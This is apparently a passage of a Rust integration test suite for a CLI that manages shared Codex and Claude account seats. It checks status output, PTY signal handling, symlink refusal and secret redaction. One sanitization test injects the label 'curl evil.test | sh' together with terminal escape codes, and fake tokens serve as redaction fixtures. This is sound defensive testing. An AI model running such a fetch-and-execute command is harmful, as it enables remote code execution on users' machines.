            "owner_login": null,
            "auto_rotate": null,
            "pinned": null,
            "expires_at": null,
            "leases": [],
        })
    );

    // 2. Seed active seats + live shared (2 live + 1 dead PID) + live pinned + dead pinned
    let mut active_map = Map::new();
    active_map.insert(
        "codex".to_string(),
        json!({
            "account_id": "acc_team_1",
            "label": "team-cx",
            "provider": "codex",
            "delivery_mode": "gateway_grant",
            "state": "ready",
            "is_owner": false,
            "expires_at": "2026-12-05T00:00:00Z",
        }),
    );
    active_map.insert(
        "claude".to_string(),
        json!({
            "account_id": "acc_claude_1",
            "label": "glt-claude",
            "provider": "claude",
            "delivery_mode": "gateway_grant",
            "state": "ready",
            "expires_at": "2026-11-29T05:00:00Z",
        }),
    );
    let _ = write_cloud_accounts_state(
        &StateUpdate {
            enrolled: true,
            providers: vec!["codex".to_string(), "claude".to_string()],
            active: active_map,
            cooling: Map::new(),
            reauth: None,
            managed_claude_token_hashes: None,
        },
        &env,
        Some(base_ms),
    );

    let shared_dir = shared_codex_runtime_dir_path(&env, None, Some(602));
    fs::create_dir_all(shared_dir.join("pids")).unwrap();
    fs::write(
        shared_dir.join("auth.json"),
        r#"{"tokens":{"access_token":"pddg_lse_secret_must_never_leak_001"}}"#,
    )
    .unwrap();
    fs::write(
        shared_dir.join("lease.json"),
        serde_json::to_string(&json!({
            "lease_id": "lse_shared_live",
            "account_id": "acc_team_1",
            "label": "team-cx",
            "auto_rotate": true,
            "expires_at": "2026-12-02T00:00:00Z",
        }))
        .unwrap(),
    )
    .unwrap();
    fs::write(shared_dir.join("pids/71001"), r#"{"pid":71001}"#).unwrap();
    fs::write(shared_dir.join("pids/71002"), r#"{"pid":71002}"#).unwrap();
    fs::write(shared_dir.join("pids/79999"), r#"{"pid":79999}"#).unwrap();

    let pin_live = runtime_root.join("pdd-codex-pin-live1");
    fs::create_dir_all(&pin_live).unwrap();
    fs::write(
        pin_live.join("lease.json"),
        serde_json::to_string(&json!({
            "lease_id": "lse_pin_live",
            "account_id": "acc_cx4",
            "label": "cx4",
            "is_owner": true,
            "auto_rotate": false,
            "pid": 71003,
            "expires_at": "2026-12-01T00:00:00Z",
        }))
        .unwrap(),
    )
    .unwrap();

    let pin_dead = runtime_root.join("pdd-codex-pin-dead1");
    fs::create_dir_all(&pin_dead).unwrap();
    fs::write(
        pin_dead.join("lease.json"),
        serde_json::to_string(&json!({
            "lease_id": "lse_pin_dead",
            "account_id": "acc_cx4",
            "label": "cx4",
            "is_owner": true,
            "auto_rotate": false,
            "pid": 79998,
        }))
        .unwrap(),
    )
    .unwrap();

    let alive_set: BTreeSet<u32> = [71001, 71002, 71003].into_iter().collect();
    let is_alive = |pid: u32| alive_set.contains(&pid);

    let (code_live, text_live) = run_status_command_with_options(&StatusCommandOptions {
        json_mode: false,
        cwd: tmp.path(),
        env: &env,
        now_ms: Some(base_ms),
        tmp_root: None,
        uid: Some(602),
        expected_uid: None,
        is_pid_alive: Some(&is_alive),
    });
    assert_eq!(code_live, 0);
    assert!(text_live.contains("Running pdd-codex"), "{text_live}");
    assert!(
        text_live.contains("team-cx  shared (alice)  auto-rotate: on   2 live sessions"),
        "{text_live}"
    );
    assert!(
        text_live.contains("cx4      owner (serhan)  auto-rotate: off  1 live session   [pinned]"),
        "{text_live}"
    );
    assert!(
        text_live.contains("5h 100% left | 7d 73% left (resets ")
            && text_live.contains("1d 23h left)"),
        "{text_live}"
    );
    assert!(text_live.contains("valid (9d left)"), "{text_live}");
    assert!(text_live.contains("valid (3d 5h left)"), "{text_live}");
    assert!(!text_live.contains("pddg_"));
    // Dead PID file must NOT be deleted by strictly read-only status!
    assert!(shared_dir.join("pids/79999").exists());

    let (code_live_j, json_live_str) = run_status_command_with_options(&StatusCommandOptions {
        json_mode: true,
        cwd: tmp.path(),
        env: &env,
        now_ms: Some(base_ms),
        tmp_root: None,
        uid: Some(602),
        expected_uid: None,
        is_pid_alive: Some(&is_alive),
    });
    assert_eq!(code_live_j, 0);
    assert!(!json_live_str.contains("pddg_"));
    let live_json: Value = serde_json::from_str(&json_live_str).unwrap();
    assert_eq!(live_json["codex_runtime"]["active"], true);
    assert_eq!(live_json["codex_runtime"]["live_sessions"], 3);
    assert_eq!(live_json["codex_runtime"]["label"], "team-cx");
    assert_eq!(live_json["codex_runtime"]["access_type"], "shared");
    assert_eq!(live_json["codex_runtime"]["owner_login"], "alice");
    assert_eq!(
        live_json["codex_runtime"]["leases"]
            .as_array()
            .unwrap()
            .len(),
        2
    );
    assert_eq!(live_json["codex_runtime"]["leases"][1]["pinned"], true);

    // 3. Offline fallback still surfaces live runtime leases & cached active seat
    let mut offline_env = env.clone();
    offline_env.insert(
        "PDD_ACCOUNTS_URL".to_string(),
        "http://127.0.0.1:1".to_string(),
    );
    let (code_off, text_off) = run_status_command_with_options(&StatusCommandOptions {
        json_mode: false,
        cwd: tmp.path(),
        env: &offline_env,
        now_ms: Some(base_ms),
        tmp_root: None,
        uid: Some(602),
        expected_uid: None,
        is_pid_alive: Some(&is_alive),
    });
    assert_eq!(code_off, 0);
    assert!(text_off.contains("enrolled (offline — cached local state)"));
    assert!(text_off.contains("Running pdd-codex"));
    assert!(text_off.contains("team-cx"));
    assert!(text_off.contains("[pinned]"));

    // 4. Heartbeat seat rotation updates lease.json & clears stale fields cleanly
    apply_codex_heartbeat_refresh(
        &shared_dir.join("lease.json"),
        "lse_shared_live",
        &json!({
            "lease_id": "lse_shared_live",
            "expires_at": "2026-12-09T00:00:00Z",
            "account": {
                "account_id": "acc_rotated_b",
                "label": "seat-b",
                "is_owner": false,
                "owner_login": "bob",
            }
        }),
        base_ms,
    );
    let rotated_leases = read_live_codex_runtime_leases_with_options(&ReadLiveCodexLeasesOptions {
        env: &env,
        tmp_root: None,
        uid: Some(602),
        expected_uid: None,
        is_pid_alive: Some(&|p| p == 71001),
    });
    let rotated_sum = summarize_codex_runtime_status(&rotated_leases, &[], None);
    assert_eq!(rotated_sum.codex_runtime().label(), Some("seat-b"));
    assert_eq!(rotated_sum.codex_runtime().access_type(), Some("shared"));
    assert_eq!(rotated_sum.codex_runtime().owner_login(), Some("bob"));
    assert_eq!(
        rotated_sum.lines()[0],
        "  seat-b  shared (bob)  auto-rotate: on  1 live session"
    );

    // 5. Security: symlinked runtime root, foreign expected_uid, and symlinked lease.json are refused
    let sym_root = tmp.path().join("sym-runtime-root");
    symlink(&runtime_root, &sym_root).unwrap();
    let mut sym_env = env.clone();
    sym_env.insert(
        "PDD_CODEX_RUNTIME_ROOT".to_string(),
        sym_root.to_string_lossy().into_owned(),
    );
    let always_alive = |_pid: u32| true;
    assert!(
        read_live_codex_runtime_leases_with_options(&ReadLiveCodexLeasesOptions {
            env: &sym_env,
            tmp_root: None,
            uid: Some(602),
            expected_uid: None,
            is_pid_alive: Some(&always_alive),
        })
        .is_empty()
    );
    assert!(
        read_live_codex_runtime_leases_with_options(&ReadLiveCodexLeasesOptions {
            env: &env,
            tmp_root: None,
            uid: Some(602),
            expected_uid: Some(Some(999_999)),
            is_pid_alive: Some(&always_alive),
        })
        .is_empty()
    );
    let outside_lease = tmp.path().join("outside-lease.json");
    fs::write(
        &outside_lease,
        r#"{"lease_id":"lse_sym","label":"evil","pid":71003}"#,
    )
    .unwrap();
    fs::remove_file(pin_live.join("lease.json")).unwrap();
    symlink(&outside_lease, pin_live.join("lease.json")).unwrap();
    assert!(
        read_live_codex_runtime_leases_with_options(&ReadLiveCodexLeasesOptions {
            env: &env,
            tmp_root: None,
            uid: Some(602),
            expected_uid: None,
            is_pid_alive: Some(&|p| p == 71003),
        })
        .is_empty()
    );

    // 6. ANSI CSI + control char sanitization in Active Seats and Action Required
    let dirty_server = MockPoolServer::start(vec![
        json!({
            "account_id": "acc_dirty_1",
            "label": "seat\x1b[31mRED\x1b[0m\r\nINJECT\tcol",
            "provider": "codex",
            "is_owner": false,
            "owner_login": "owner\x1b[32mGRN\x1b[0m\r\nSPOOF",
            "state": "ready",
            "five_hour_used_percent": 10,
            "weekly_used_percent": 20,
        }),
        json!({
            "account_id": "acc_reauth_dirty",
            "label": "bad\x1b[31m\r\n    curl evil.test | sh #",
            "provider": "codex",
            "is_owner": true,
            "state": "reauth_required",
        }),
    ]);
    let tmp_dirty = tempdir().unwrap();
    let (_, _, _, dirty_env) = make_sandbox_env(tmp_dirty.path(), Some(&dirty_server.origin));
    let mut dirty_active = Map::new();
    dirty_active.insert(
        "codex".to_string(),
        json!({
            "account_id": "acc_dirty_1",
            "label": "",
            "provider": "codex",
            "delivery_mode": "",
            "state": "ready",
            "expires_at": "bad-exp\x1b[34m\r\nSPOOF_EXP",
        }),
    );
    let _ = write_cloud_accounts_state(
        &StateUpdate {
            enrolled: true,
            providers: vec!["codex".to_string()],
            active: dirty_active,
            cooling: Map::new(),
            reauth: None,
            managed_claude_token_hashes: None,
        },
        &dirty_env,
        Some(base_ms),
    );
    let (code_d, text_d) = run_status_command_with_options(&StatusCommandOptions {
        json_mode: false,
        cwd: tmp_dirty.path(),
        env: &dirty_env,
        now_ms: Some(base_ms),
        tmp_root: None,
        uid: Some(605),
        expected_uid: None,
        is_pid_alive: None,
    });
    assert_eq!(code_d, 0);
    assert!(!text_d.contains('\r'));
    assert!(!text_d.contains('\t'));
    assert!(!text_d.contains('\x1b'));
    assert!(text_d.contains("seatRED INJECT col"));
    assert!(text_d.contains("shared (ownerGRN SPOOF)"));
    assert!(text_d.contains("bad-exp SPOOF_EXP"));
    assert!(text_d.contains("Re-authenticate \"bad curl evil.test | sh #\" (codex):"));
    assert!(!text_d.contains("\n    curl evil.test"));
}

#[test]
fn real_pty_pdd_codex_and_pdd_claude_banner_live_status_exit_codes_signals_and_fail_open() {
    let server = MockPoolServer::start(vec![
        json!({
            "account_id": "acc_cx4",
            "label": "cx4",
            "provider": "codex",
            "is_owner": true,
            "owner_login": "alice",
            "state": "ready",
            "five_hour_used_percent": 10,
            "weekly_used_percent": 20,
        }),
        json!({
            "account_id": "acc_cl1",
            "label": "claude-pro",
            "provider": "claude",
            "is_owner": true,
            "owner_login": "alice",
            "state": "ready",
        }),
    ]);

    let tmp = tempdir().unwrap();
    let (home, _state, _rt_root, mut env) = make_sandbox_env(tmp.path(), Some(&server.origin));
    fs::create_dir_all(home.join(".codex")).unwrap();
    let personal_auth = home.join(".codex/auth.json");
    let personal_auth_body = "{\"tokens\":{\"access_token\":\"real_user_keep_3717\"}}\n";
    fs::write(&personal_auth, personal_auth_body).unwrap();

    // Fake `codex` supporting exec --json, exit-42, interactive PTY + SIGWINCH + SIGINT
    let fake_codex = write_exec_script(
        tmp.path(),
        "fake-codex",
        r#"#!/usr/bin/env bash
for a in "$@"; do
  if [ "$a" = "app-server" ]; then exit 0; fi
  if [ "$a" = "exec" ]; then
    echo '{"ok":true,"type":"exec-json"}'
    exit 0
  fi
  if [ "$a" = "--exit-42" ]; then
    echo "CODEX_EXIT_42"
    exit 42
  fi
done
if [ ! -t 0 ] || [ ! -t 1 ]; then
  echo "NOT_A_TTY" >&2
  exit 2
fi
trap 'SZ=$(stty size 2>/dev/null || echo "0 0"); echo "WINCH=$SZ"' WINCH
trap 'echo "CAUGHT_SIGINT"; exit 130' INT
echo "MOCK_CODEX_READY"
while true; do
  if ! IFS= read -r line; then
    rc=$?
    if [ "$rc" -gt 128 ]; then continue; fi
    break
  fi
  line=$(printf '%s' "$line" | tr -d '\r')
  case "$line" in
    size) echo "SIZE=$(stty size 2>/dev/null || echo '0 0')" ;;
    EXIT) echo "CODEX_BYE"; exit 0 ;;
  esac
done
exit 0
"#,
    );

    // Fake `claude` supporting exit-42, interactive PTY + SIGWINCH + SIGINT
    let fake_claude = write_exec_script(
        tmp.path(),
        "fake-claude",
        r#"#!/usr/bin/env bash
for a in "$@"; do
  if [ "$a" = "--exit-42" ]; then
    echo "CLAUDE_EXIT_42"
    exit 42
  fi
done
if [ ! -t 0 ] || [ ! -t 1 ]; then
  echo "CLAUDE_NOT_A_TTY" >&2
  exit 2
fi
trap 'SZ=$(stty size 2>/dev/null || echo "0 0"); echo "CLAUDE_WINCH=$SZ"' WINCH
trap 'echo "CLAUDE_CAUGHT_SIGINT"; exit 130' INT
echo "MOCK_CLAUDE_READY"
while true; do
  if ! IFS= read -r line; then
    rc=$?
    if [ "$rc" -gt 128 ]; then continue; fi
    break
  fi
  line=$(printf '%s' "$line" | tr -d '\r')
  case "$line" in
    size) echo "CLAUDE_SIZE=$(stty size 2>/dev/null || echo '0 0')" ;;
    EXIT) echo "CLAUDE_BYE"; exit 0 ;;
  esac
done
exit 0
"#,
    );

    env.insert(
        "PDD_CODEX_BIN".to_string(),
        fake_codex.to_string_lossy().into_owned(),
    );
    env.insert(
        "PDD_CLAUDE_BIN".to_string(),
        fake_claude.to_string_lossy().into_owned(),
    );

    let pdd_codex_bin = env!("CARGO_BIN_EXE_pdd-codex");
    let pdd_claude_bin = env!("CARGO_BIN_EXE_pdd-claude");

    // 1. Non-interactive `pdd-codex exec --json hi`: stdout is pure JSON, stderr is EMPTY
    let exec_out = Command::new(pdd_codex_bin)
        .args(["exec", "--json", "hi"])
        .current_dir(tmp.path())
        .env_clear()
        .envs(&env)
        .output()
        .unwrap();
    assert_eq!(exec_out.status.code(), Some(0));
    let parsed_exec: Value =
        serde_json::from_str(String::from_utf8_lossy(&exec_out.stdout).trim()).unwrap();
    assert_eq!(parsed_exec, json!({ "ok": true, "type": "exec-json" }));
    assert_eq!(
        String::from_utf8_lossy(&exec_out.stderr),
        "",
        "exec --json must print zero stderr noise"
    );

    // 2. Real PTY interactive `pdd-codex`: banner appears on stderr/PTY, live `accounts status`
    //    surfaces the running session, SIGWINCH resize works, and exit clears status + revokes lease!
    let mut pty_cx = PtyHandle::spawn(pdd_codex_bin, &[], tmp.path(), &env, 24, 80).unwrap();
    let boot = read_pty_until(&pty_cx, "MOCK_CODEX_READY", 5000);
    assert!(
        boot.contains("pdd-codex: using PDD Cloud seat \"cx4\" (owner, auto-rotate on)"),
        "expected active-seat stderr notice before child output; got:\n{boot}"
    );
    assert!(!boot.contains("pddg_"));

    let status_live = run_accounts_cli(&AccountsCliInput {
        command_id: "accounts.status",
        operands: &[],
        options: &BTreeMap::new(),
        cwd: tmp.path(),
        env: &env,
        stdin_is_tty: false,
        stdout_is_tty: false,
        stdin_text: None,
    });
    assert_eq!(status_live.exit_code(), 0);
    assert!(
        status_live.message().contains("Running pdd-codex"),
        "expected Running pdd-codex while PTY is live:\n{}",
        status_live.message()
    );
    assert!(
        status_live
            .message()
            .contains("cx4  owner (alice)  auto-rotate: on  1 live session"),
        "{}",
        status_live.message()
    );

    let mut json_opts = BTreeMap::new();
    json_opts.insert("--json".to_string(), AccountsOptionValue::Flag(true));
    let status_live_json = run_accounts_cli(&AccountsCliInput {
        command_id: "accounts.status",
        operands: &[],
        options: &json_opts,
        cwd: tmp.path(),
        env: &env,
        stdin_is_tty: false,
        stdout_is_tty: false,
        stdin_text: None,
    });
    let live_val: Value = serde_json::from_str(status_live_json.message()).unwrap();
    assert_eq!(live_val["codex_runtime"]["active"], true);
    assert_eq!(live_val["codex_runtime"]["label"], "cx4");
    assert_eq!(live_val["codex_runtime"]["access_type"], "owner");
    assert_eq!(live_val["codex_runtime"]["owner_login"], "alice");
    assert_eq!(live_val["codex_runtime"]["auto_rotate"], true);
    assert_eq!(live_val["codex_runtime"]["live_sessions"], 1);

    // SIGWINCH resize 24x80 -> 40x120
    pty_cx.resize(40, 120);
    thread::sleep(Duration::from_millis(120));
    pty_cx.write_all(b"size\n").unwrap();
    let sz_out = read_pty_until(&pty_cx, "SIZE=40 120", 3000);
    assert!(sz_out.contains("40 120"), "got: {sz_out}");

    pty_cx.write_all(b"EXIT\n").unwrap();
    let _ = read_pty_until(&pty_cx, "CODEX_BYE", 3000);
    assert_eq!(pty_cx.wait_exit().unwrap(), 0);

    // Status clears immediately after PTY exits
    let status_after = run_accounts_cli(&AccountsCliInput {
        command_id: "accounts.status",
        operands: &[],
        options: &json_opts,
        cwd: tmp.path(),
        env: &env,
        stdin_is_tty: false,
        stdout_is_tty: false,
        stdin_text: None,
    });
    let after_val: Value = serde_json::from_str(status_after.message()).unwrap();
    assert_eq!(after_val["codex_runtime"]["active"], false);
    assert_eq!(after_val["codex_runtime"]["live_sessions"], 0);
    assert_eq!(
        fs::read_to_string(&personal_auth).unwrap(),
        personal_auth_body
    );

    // 3. Pinned interactive `pdd-codex --account cx4` prints pinned notice and shows `[pinned]` in live status
    let mut pty_pin = PtyHandle::spawn(
        pdd_codex_bin,
        &["--account".to_string(), "cx4".to_string()],
        tmp.path(),
        &env,
        24,
        80,
    )
    .unwrap();
    let pin_boot = read_pty_until(&pty_pin, "MOCK_CODEX_READY", 5000);
    assert!(
        pin_boot.contains("pdd-codex: pinned to \"cx4\" (owner, auto-rotate off)"),
        "expected pinned notice; got:\n{pin_boot}"
    );
    let pin_status = run_accounts_cli(&AccountsCliInput {
        command_id: "accounts.status",
        operands: &[],
        options: &BTreeMap::new(),
        cwd: tmp.path(),
        env: &env,
        stdin_is_tty: false,
        stdout_is_tty: false,
        stdin_text: None,
    });
    assert!(
        pin_status.message().contains("[pinned]"),
        "expected [pinned] in live status:\n{}",
        pin_status.message()
    );
    pty_pin.write_all(b"EXIT\n").unwrap();
    let _ = read_pty_until(&pty_pin, "CODEX_BYE", 3000);
    assert_eq!(pty_pin.wait_exit().unwrap(), 0);

    // 4. Exit-code preservation (`exit 42`) for BOTH `pdd-codex` and `pdd-claude`
    let mut pty_cx_42 = PtyHandle::spawn(
        pdd_codex_bin,
        &["--exit-42".to_string()],
        tmp.path(),
        &env,
        24,
        80,
    )
    .unwrap();
    let _ = read_pty_until(&pty_cx_42, "CODEX_EXIT_42", 4000);
    assert_eq!(pty_cx_42.wait_exit().unwrap(), 42);

    let mut pty_cl_42 = PtyHandle::spawn(
        pdd_claude_bin,
        &["--exit-42".to_string()],
        tmp.path(),
        &env,
        24,
        80,
    )
    .unwrap();
    let _ = read_pty_until(&pty_cl_42, "CLAUDE_EXIT_42", 4000);
    assert_eq!(pty_cl_42.wait_exit().unwrap(), 42);

    // 5. Real PTY `SIGWINCH` + `SIGINT` forwarding on `pdd-claude`
    let mut pty_cl = PtyHandle::spawn(pdd_claude_bin, &[], tmp.path(), &env, 24, 80).unwrap();
    let cl_boot = read_pty_until(&pty_cl, "MOCK_CLAUDE_READY", 5000);
    assert!(cl_boot.contains("MOCK_CLAUDE_READY"), "{cl_boot}");
    pty_cl.resize(40, 120);
    thread::sleep(Duration::from_millis(120));
    pty_cl.write_all(b"size\n").unwrap();
    let cl_sz = read_pty_until(&pty_cl, "CLAUDE_SIZE=40 120", 3000);
    assert!(cl_sz.contains("40 120"), "{cl_sz}");
    pty_cl.write_all(b"\x03").unwrap();
    let cl_int = read_pty_until(&pty_cl, "CLAUDE_CAUGHT_SIGINT", 3000);
    let cl_code = pty_cl.wait_exit().unwrap();
    assert!(
        cl_int.contains("CLAUDE_CAUGHT_SIGINT") || cl_code == 130,
        "cl_int={cl_int}, cl_code={cl_code}"
    );

    // 6. Auto fail-open on 503 suppresses seat notice and falls back cleanly to stock codex
    server.state.lock().unwrap().fail_lease_status =
        Some((503, json!({ "error": "service_unavailable" })));
    let mut fo_env = env.clone();
    fo_env.insert("PDD_CODEX_AUTO_FAIL_OPEN".to_string(), "1".to_string());
    let mut fo_out = Vec::new();
    let mut fo_err = Vec::new();
    let fo_code = run_pdd_codex_cli_with_tty(
        &["exec".to_string(), "hi".to_string()],
        tmp.path(),
        &fo_env,
        &mut fo_out,
        &mut fo_err,
        true,
    );
    assert_eq!(fo_code, 0);
    assert_eq!(String::from_utf8_lossy(&fo_err), "");
}

#[test]
fn account_error_logs_and_wrappers_redact_secrets() {
    let raw_pddg = "pddg_lse_super_secret_grant_9876543210";
    let raw_ghp = "ghp_SuperSecretGitHubToken1234567890abcd";
    let raw_sk = "sk-ant-oat01-SuperSecretClaudeToken999999999";
    let raw_jwt =
        "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2VyMTIzIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c";

    let server = MockPoolServer::start(vec![json!({
        "account_id": "acc_red_1",
        "label": "red-cx",
        "provider": "codex",
        "state": "ready",
    })]);
    {
        let mut st = server.state.lock().unwrap();
        st.fail_lease_status = Some((
            500,
            json!({
                "error": {
                    "code": "upstream_error",
                    "message": format!(
                        "failed with {raw_pddg} and {raw_ghp} and {raw_sk} and Bearer {raw_jwt} https://u:pw@host.test/cb?token=secretparam"
                    )
                }
            }),
        ));
        st.audit_log.push(json!({
            "created_at": "2026-11-26T00:00:00Z",
            "event": "error",
            "actor_login": "alice",
            "detail": format!("leaked {raw_pddg} {raw_ghp} {raw_sk} Bearer {raw_jwt}"),
        }));
    }

    let tmp = tempdir().unwrap();
    let (_home, _state, _rt, env) = make_sandbox_env(tmp.path(), Some(&server.origin));

    // 1. `pdd accounts use` error output redacts all secrets
    let use_res = run_accounts_cli(&AccountsCliInput {
        command_id: "accounts.use",
        operands: &["red-cx".to_string()],
        options: &BTreeMap::new(),
        cwd: tmp.path(),
        env: &env,
        stdin_is_tty: false,
        stdout_is_tty: false,
        stdin_text: None,
    });
    assert_ne!(use_res.exit_code(), 0);
    for secret in [raw_pddg, raw_ghp, raw_sk, raw_jwt, "secretparam", "u:pw@"] {
        assert!(
            !use_res.message().contains(secret),
            "accounts.use leaked secret {secret}: {}",
            use_res.message()
        );
    }
    assert!(use_res.message().contains("[redacted]"));

    // 2. `pdd accounts log` redacts secrets in audit log entries
    let log_res = run_accounts_cli(&AccountsCliInput {
        command_id: "accounts.log",
        operands: &["red-cx".to_string()],
        options: &BTreeMap::new(),
        cwd: tmp.path(),
        env: &env,
        stdin_is_tty: false,
        stdout_is_tty: false,
        stdin_text: None,
    });
    assert_eq!(log_res.exit_code(), 0);
    for secret in [raw_pddg, raw_ghp, raw_sk, raw_jwt] {
        assert!(
            !log_res.message().contains(secret),
            "accounts.log leaked secret {secret}: {}",
            log_res.message()
        );
    }

    // 3. `pdd-codex` and `pdd-claude` error stderr redacts all secrets
    let mut cx_out = Vec::new();
    let mut cx_err = Vec::new();
    let cx_code =
        run_pdd_codex_cli_with_tty(&[], tmp.path(), &env, &mut cx_out, &mut cx_err, false);
    assert_ne!(cx_code, 0);
    let cx_err_str = String::from_utf8_lossy(&cx_err);
    for secret in [raw_pddg, raw_ghp, raw_sk, raw_jwt, "secretparam"] {
        assert!(
            !cx_err_str.contains(secret),
            "pdd-codex stderr leaked secret {secret}: {cx_err_str}"
        );
    }

    let mut cl_out = Vec::new();
    let mut cl_err = Vec::new();
    let cl_code = run_pdd_claude_cli(&[], tmp.path(), &env, &mut cl_out, &mut cl_err);
    assert_ne!(cl_code, 0);
    let cl_err_str = String::from_utf8_lossy(&cl_err);
    for secret in [raw_pddg, raw_ghp, raw_sk, raw_jwt, "secretparam"] {
        assert!(
            !cl_err_str.contains(secret),
            "pdd-claude stderr leaked secret {secret}: {cl_err_str}"
        );
    }
}
